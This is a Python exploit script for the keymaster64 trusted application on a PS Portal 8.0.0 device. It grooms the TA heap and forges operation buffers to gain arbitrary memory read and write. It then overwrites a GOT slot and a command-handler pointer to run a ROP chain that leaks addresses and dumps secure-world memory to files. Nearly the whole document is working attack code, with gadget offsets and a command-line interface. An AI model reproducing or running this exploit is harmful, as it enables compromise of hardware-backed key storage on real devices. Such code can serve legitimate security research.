#!/usr/bin/env python3
"""PS Portal 8.0.0 keymaster64 TA ROP port.

Usage:
    python -I kmrop.py IMAGE_BASE LIBQSEE_BASE [--dry] [--read ADDR:LEN ...]

The live TA heap/operation primitives come from kmportal.py:
  * 16-slot grooming + selftest give a live encrypt operation whose
    {BUF,BUFSIZE,BUFLEN} can be rewritten by the forged PURPOSE write.
  * read16(A)  = forge {A,16,16} + UPDATE(32 bytes) -> decrypt first block.
  * write_mem(A,data) = forge {A,len(data),0} + UPDATE(data) -> arbitrary write.

Then the Redmi-2023 ROP chain is ported to the Portal 8.0.0 build:
  GOT slot used by TA_PIVOT's failing stack-guard call := TA_G1
  0x2119 handler field := TA_PIVOT (mov sp,x23; guard check; bl qsee_err_fatal)
  A1: leak request-body TA VA through status
  A2: leak dispatcher x20/frame through status
  R*: TA_POP -> libqsee call site -> TA_MEMCPY(request+0x400, src, n) -> ZEROPOP -> EXIT

Usage of --read: src:len (decimal or 0x).
"""
import pathlib
import struct
import sys
import time

HERE = str(pathlib.Path(__file__).resolve().parent)
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import kmportal as kp
import kmraw
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

# Portal 8.0.0 keymaster64 image-relative offsets, derived from memory dumps.
TABLE = 0x45580
ENTRY = 39
ENTRY_ADDR = TABLE + 16 * ENTRY          # 0x457f0
HANDLER_FIELD = ENTRY_ADDR + 8           # 0x457f8
ORIG_HANDLER = 0x213F0
GOT_ERR_FATAL = 0x47280                  # slot used by TA_PIVOT's PLT stub (image+0x4e0)
TA_PIVOT = 0x15D68                       # mov sp,x23; canary check; b.ne -> bl qsee_err_fatal
TA_EXIT = 0x15D84                        # sub sp,x29,#0x30; restore x29/x30/x20-x19/x22-x21; ldr x23,[sp],#0x40; ret
TA_G1 = 0x37CDC                          # ldr x30,[sp,#0xf0]; add sp,sp,#0x100; ret
TA_X0X20 = 0x38744                       # ldp x19,x30,[sp,#0x10]; mov x0,x20; ldp x21,x20,[sp],#0x20; ret
TA_POP = 0x39714                         # ldp x19,x30,[sp,#0x30]; ldp x21,x20,[sp,#0x20]; add sp,sp,#0x40; ret
TA_ZEROPOP = 0x1C74                      # ldp x29,x30,[sp,#0x10]; ldr x19,[sp],#0x20; mov w0,wzr; ret
TA_MEMCPY = 0x37E88                      # TA memcpy (leaf)
LIB_CALL = 0x49FAC                       # libqsee: ldr x8,[x20,#0x138]; mov x0,x20; mov x1,x21; mov x2,x19; blr x8; epilogue
JUNK = 0x5A5A5A5A5A5A5A5A
REQ_DUMP = 0x1000
READ_OFF = 0x400


def qwords(words):
    return b''.join(struct.pack('<Q', w & ((1 << 64) - 1)) for w in words)


def dec16(out16):
    d = Cipher(algorithms.AES(kp.require_key()), modes.ECB()).decryptor()
    return d.update(out16) + d.finalize()


def setup_reader(sess):
    """Same 16-slot grooming + selftest as kmportal.run_reader, without reads."""
    leak_blob = kp.require_blob()
    kp.require_key()
    fkeys = []
    for i, n in enumerate(kp.FILL13):
        idb = bytes([0x41 + (n & 0xF)]) * n
        fkeys.append((sess.genkey(idb), idb))
    for i in range(13):
        blob, idb = fkeys[i]
        h = sess.begin(blob, 0, 1, 1, extra=(kp.P(kp.cb.APPLICATION_ID, kp.B(idb)),))
        sess.handles.append(h)
    pre = [sess.begin(leak_blob, 0, 1, 1) for _ in range(2)]
    sess.handles.extend(pre)
    target = sess.begin(leak_blob, 0, 1, 64)
    sess.target = target
    r = sess.update(target, bytes(range(15)))
    if kp.status(r) != 0:
        raise RuntimeError('target UPDATE 15 -> %d' % kp.status(r))
    for h in pre:
        sess.handles.remove(h)
        s, out = sess.finish(h)
        if s != 0:
            raise RuntimeError('pre-op FINISH -> %d' % s)
    # selftest: set BUFLEN=16 only and verify the UPDATE path
    sf = sess.forged_getc(0x4FC, [16])
    if sf != -33:
        raise RuntimeError('selftest forged GETC -> %d (expected -33)' % sf)
    probe = bytes([(0x60 + i) & 0xFF for i in range(32)])
    r = sess.update(target, probe)
    out = kp.outbytes(r)
    if kp.status(r) != 0 or len(out) != 48:
        raise RuntimeError('selftest UPDATE -> status %d out %d' % (kp.status(r), len(out)))
    head = dec16(out[:16])
    if head[:15] != bytes(range(15)):
        raise RuntimeError('selftest decrypt mismatch: %s' % head.hex())
    sess.armed = True
    print('setup OK: target=%#x, selftest known bytes=%s' % (target, head[:15].hex()))


def read16(sess, addr):
    lo, hi = addr & 0xFFFFFFFF, (addr >> 32) & 0xFFFFFFFF
    if hi:
        raise RuntimeError('addr above 4GB: %#x' % addr)
    sf = sess.forged_getc(0x4F8, [lo, hi, 16, 0, 16, 0])
    if sf != -33:
        raise RuntimeError('read16 forged GETC at %#x -> %d' % (addr, sf))
    sess.armed = True
    inp = bytes([(0x90 + i) & 0xFF for i in range(32)])
    r = sess.update(sess.target, inp)
    s = kp.status(r)
    out = kp.outbytes(r)
    if s != 0 or len(out) != 48:
        raise RuntimeError('read16 UPDATE %#x -> status %d out %d' % (addr, s, len(out)))
    e = Cipher(algorithms.AES(kp.require_key()), modes.ECB()).encryptor()
    if out[16:48] != e.update(inp) + e.finalize():
        raise RuntimeError('read16 self-check failed at %#x' % addr)
    return dec16(out[:16])


def write_mem(sess, addr, data):
    """Forge {BUF=addr, BUFSIZE=len(data), BUFLEN=0}; UPDATE copies data to addr."""
    n = len(data)
    lo, hi = addr & 0xFFFFFFFF, (addr >> 32) & 0xFFFFFFFF
    if hi:
        raise RuntimeError('addr above 4GB: %#x' % addr)
    sf = sess.forged_getc(0x4F8, [lo, hi, n, 0, 0, 0])
    if sf != -33:
        raise RuntimeError('write_mem forged GETC at %#x -> %d' % (addr, sf))
    sess.armed = True
    r = sess.update(sess.target, data)
    s = kp.status(r)
    if s != 0:
        raise RuntimeError('write_mem UPDATE %#x len %d -> status %d body %s'
                           % (addr, n, s, kp.data_out(r)))
    return s


def build_rop(image, first, words=(), extra=None):
    req = bytearray(REQ_DUMP - 8)
    struct.pack_into('<II', req, 0, 0x2119, 0)
    struct.pack_into('<Q', req, 4 + 0xF0, image + first if first < 0x1000000 else first)
    if words:
        req[0x104:0x104 + 8 * len(words)] = qwords(words)
    if extra:
        for off, data in extra:
            req[off:off + len(data)] = data
    return bytes(req)


def status_of(r):
    return struct.unpack_from('<i', r['status'], 0)[0]


def main(argv):
    if len(argv) < 3:
        raise SystemExit('usage: kmrop.py IMAGE_BASE LIBQSEE_BASE [--dry] [--read ADDR:LEN]...')
    image = int(argv[1], 0)
    lib = int(argv[2], 0)
    dry = '--dry' in argv
    reads = []
    for i, a in enumerate(argv):
        if a == '--read' and i + 1 < len(argv):
            spec = argv[i + 1]
            if ':' in spec:
                aa, n = spec.split(':', 1)
                reads.append((int(aa, 0), int(n, 0)))
            else:
                reads.append((int(spec, 0), 0x80))
    sess = kp.Session(rsplen=0x200)
    ok = False
    overwritten = False
    try:
        print('GET_VERSION before: %d' % kp.status(sess.ch.send(bytes.fromhex('00020000'))))
        setup_reader(sess)

        got_addr = image + GOT_ERR_FATAL
        handler_addr = image + HANDLER_FIELD
        orig_got_b = read16(sess, got_addr)[:8]
        orig_got = struct.unpack('<Q', orig_got_b)[0]
        cur_handler_b = read16(sess, handler_addr)[:8]
        cur_handler = struct.unpack('<Q', cur_handler_b)[0]
        expected_handler = image + ORIG_HANDLER
        print('orig GOT slot @%#x = %#x (lib+%#x)' % (got_addr, orig_got, orig_got - lib))
        print('cur  handler  @%#x = %#x (expected %#x)' % (handler_addr, cur_handler, expected_handler))
        if cur_handler != expected_handler:
            raise RuntimeError('handler field mismatch: aborting before any GOT/handler write')
        if not (lib < orig_got < lib + 0x100000):
            raise RuntimeError('GOT slot does not point into assumed libqsee base: aborting')
        if dry:
            print('DRY: no writes performed')
            return
        # 1. GOT slot -> TA_G1
        write_mem(sess, got_addr, struct.pack('<Q', image + TA_G1))
        overwritten = True
        print('GOT slot overwritten with TA_G1 = %#x' % (image + TA_G1))
        # 2. 0x2119 handler -> TA_PIVOT
        write_mem(sess, handler_addr, struct.pack('<Q', image + TA_PIVOT))
        print('0x2119 handler overwritten with TA_PIVOT = %#x' % (image + TA_PIVOT))
        # verify both writes landed
        chk_got = struct.unpack('<Q', read16(sess, got_addr)[:8])[0]
        chk_handler = struct.unpack('<Q', read16(sess, handler_addr)[:8])[0]
        print('write-back verify: GOT=%#x handler=%#x' % (chk_got, chk_handler))
        if chk_got != image + TA_G1 or chk_handler != image + TA_PIVOT:
            raise RuntimeError('write verification failed')

        # A1: first gadget = TA_EXIT
        req = build_rop(image, TA_EXIT)
        r = sess.ch.raw_rop(req)
        st = status_of(r)
        req_va = st & 0xFFFFFFFF
        print('A1 status=%#x (signed %d)' % (req_va, st))
        if req_va == 0 or (req_va & 3):
            raise RuntimeError('A1 did not return a 4-aligned request body address')
        print('  request body TA VA = %#x' % req_va)

        # A2: TA_X0X20 leaks x20
        req = build_rop(image, TA_X0X20, [JUNK, JUNK, JUNK, image + TA_EXIT])
        r = sess.ch.raw_rop(req)
        st2 = status_of(r)
        x20 = st2 & 0xFFFFFFFF
        print('A2 status=%#x (signed %d)' % (x20, st2))
        if x20 == 0 or (x20 & 7) or x20 == req_va:
            raise RuntimeError('A2 did not return a frame pointer')
        sp_h = (x20 - 0x58) & 0xFFFFFFFF
        x29_orig = (x20 - 0x18) & 0xFFFFFFFF
        print('  dispatcher sp_h=%#x, frame x29=%#x' % (sp_h, x29_orig))

        call = lib + LIB_CALL
        if not reads:
            reads = [(image + TABLE, 0x80), (sp_h, 0x80)]
        for src, n in reads:
            n = min(n, REQ_DUMP - READ_OFF - 0x140)
            w = ([JUNK] * 4 + [src, req_va + READ_OFF, n, call] + [JUNK] * 6 +
                 [x29_orig, image + TA_ZEROPOP, JUNK, JUNK, x29_orig, image + TA_EXIT])
            req = build_rop(image, TA_POP, w,
                            [(4 + READ_OFF + 0x138, struct.pack('<Q', image + TA_MEMCPY))])
            r = sess.ch.raw_rop(req)
            st3 = status_of(r)
            data = bytes(r['req'][4 + READ_OFF:4 + READ_OFF + n])
            print('ROP read %#x len %#x -> status %d, data %s' % (src, n, st3, data[:0x40].hex()))
            if src == image + TABLE:
                # sanity: first command table entry is cmd=0x3108 flags=1 handler=image+0x267e8
                cmd, fl, hp = struct.unpack_from('<IIQ', data, 0)
                print('  table[0] = cmd=%#x flags=%#x handler=%#x' % (cmd, fl, hp))
                if cmd != 0x3108 or hp != image + 0x267E8:
                    raise RuntimeError('command table readback mismatch')
            if len(data) == n and n > 0:
                pathlib.Path(kp.OUT, 'rop_read_%x_%x.bin' % (src, n)).write_bytes(data)
        ok = True
    finally:
        # Restore handler and GOT before anything else, if we still have a live TA.
        try:
            if overwritten and 'got_addr' in locals() and 'orig_got' in locals() and 'image' in locals():
                # restore handler first
                write_mem(sess, image + HANDLER_FIELD, struct.pack('<Q', image + ORIG_HANDLER))
                print('restore: handler field -> %#x' % (image + ORIG_HANDLER))
                write_mem(sess, image + GOT_ERR_FATAL, struct.pack('<Q', orig_got))
                print('restore: GOT slot -> %#x' % orig_got)
                print('restore verify: handler=%#x GOT=%#x' % (
                    struct.unpack('<Q', read16(sess, image + HANDLER_FIELD)[:8])[0],
                    struct.unpack('<Q', read16(sess, image + GOT_ERR_FATAL)[:8])[0]))
        except Exception as e:
            print('restore failed:', repr(e))
        try:
            sess.cleanup()
        finally:
            sess.close()
    print('ROP port result:', 'OK' if ok else 'FAILED')


if __name__ == '__main__':
    main(sys.argv)
